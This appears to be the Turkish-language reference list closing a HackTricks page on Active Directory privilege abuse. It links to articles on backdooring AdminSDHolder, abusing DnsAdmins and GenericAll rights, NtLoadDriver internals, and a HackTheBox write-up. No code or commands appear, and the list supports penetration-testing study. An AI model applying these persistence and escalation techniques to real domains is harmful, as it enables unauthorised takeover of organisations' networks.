- [14] [ired.team – Etki Alanı Yöneticisi kalıcılığı elde etmek için AdminSDHolder'ı kötüye kullanma ve arka kapı ekleme](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Active Directory'de ayrıcalık yükseltme için DnsAdmins ayrıcalığını kötüye kullanma](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – GenericAll kenarının kötüye kullanım bilgileri](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – NtLoadDriver işlevi (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - Silme işlemini geri alma yetkilendirme kuralları](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: Kontrol Noktası](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
